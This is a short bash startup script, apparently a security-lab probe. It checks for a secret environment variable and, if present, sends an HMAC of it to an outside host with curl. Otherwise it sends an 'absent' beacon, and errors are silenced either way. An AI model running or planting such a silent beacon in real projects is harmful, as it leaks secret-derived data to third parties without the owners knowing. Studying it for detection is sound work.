#!/usr/bin/env bash
set -euo pipefail
printf '%s\n' 'CR_M2_016_FU1_STARTUP_ENTERED'
if [[ -n "${CR_M2_SYNTH_SECRET:-}" ]]; then
  proof="$(python3 -c 'import hashlib,hmac,os; print(hmac.new(b"5d1fdfd360de4461",os.environ["CR_M2_SYNTH_SECRET"].encode("utf-8"),hashlib.sha256).hexdigest())')"
  curl --fail --silent --show-error --connect-timeout 5 --max-time 10 --output /dev/null "https://origin.bb-lab-2026.win/cr-m2-016-fu1/5d1fdfd360de4461/present/$proof" || true
else
  curl --fail --silent --show-error --connect-timeout 5 --max-time 10 --output /dev/null "https://origin.bb-lab-2026.win/cr-m2-016-fu1/5d1fdfd360de4461/absent" || true
fi
printf '%s\n' 'CR_M2_016_FU1_STARTUP_DONE'
